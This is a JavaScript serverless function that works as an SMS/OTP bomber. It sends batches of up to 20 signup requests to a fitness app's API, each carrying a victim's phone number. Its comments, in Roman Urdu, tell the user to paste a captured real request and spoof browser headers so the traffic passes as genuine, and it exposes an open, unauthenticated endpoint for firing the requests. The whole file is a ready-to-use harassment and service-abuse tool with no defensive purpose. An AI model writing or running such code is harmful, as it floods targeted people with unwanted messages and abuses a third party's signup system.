// ================= CONFIG — APNI CAPTURED REQUEST YAHAN PASTE KARO =================
const CONFIG = {
  url: "https://prod.fitflexapp.com/api/users/signupV1",
  method: "POST",
  // DevTools → Network → request → "Copy as cURL" se exact headers lo.
  // Sirf wo headers rakho jo zaroori hain (Content-Type, User-Agent, Accept, koi auth/device id).
  headers: {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Origin": "https://fitflexapp.com",
    "Referer": "https://fitflexapp.com/",
    // "x-device-id": "...",   // agar request me hai to YAHAN daalo
    // "Cookie": "...",        // agar chahiye
  },
  // Body template — {phone} ko runtime par replace kiya jayega.
  // Baqi fields (deviceId, countryCode, name, password...) wahi rakho jo request me thay.
  bodyTemplate: {
    phone: "{phone}",
    // countryCode: "92",
    // deviceId: "some-uuid",
  },
};
// ==================================================================================

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function sendOne(phone) {
  const body = JSON.parse(
    JSON.stringify(CONFIG.bodyTemplate).replaceAll("{phone}", phone)
  );

  const controller = new AbortController();
  const t = setTimeout(() => controller.abort(), 8000); // per-request timeout

  try {
    const r = await fetch(CONFIG.url, {
      method: CONFIG.method,
      headers: CONFIG.headers,
      body: CONFIG.method === "GET" ? undefined : JSON.stringify(body),
      signal: controller.signal,
    });
    const text = await r.text();
    return { ok: r.ok, status: r.status, snippet: text.slice(0, 120) };
  } catch (e) {
    return { ok: false, status: 0, error: e.name === "AbortError" ? "timeout" : String(e) };
  } finally {
    clearTimeout(t);
  }
}

export default async function handler(req, res) {
  // ---- CORS ----
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  if (req.method === "OPTIONS") return res.status(204).end();
  if (req.method !== "POST") return res.status(405).json({ error: "POST only" });

  // ---- Input ----
  let payload = req.body;
  if (typeof payload === "string") {
    try { payload = JSON.parse(payload); } catch { payload = {}; }
  }
  const phone = (payload?.phone || "").trim();
  const count = Math.min(Math.max(parseInt(payload?.count ?? 1, 10) || 1, 1), 20);
  const gap = Math.min(Math.max(parseInt(payload?.gap ?? 400, 10) || 400, 0), 3000);

  if (!phone) return res.status(400).json({ error: "phone required" });

  // ---- Fire (parallel chunks, timeout-safe) ----
  const started = Date.now();
  const results = [];
  for (let i = 0; i < count; i += 5) {
    const chunk = Array.from({ length: Math.min(5, count - i) }, () => sendOne(phone));
    results.push(...(await Promise.all(chunk)));
    if (i + 5 < count) await sleep(gap);
  }

  const ok = results.filter((r) => r.ok).length;
  res.status(200).json({
    phone,
    requested: count,
    success: ok,
    failed: count - ok,
    ms: Date.now() - started,
    results,
  });
}
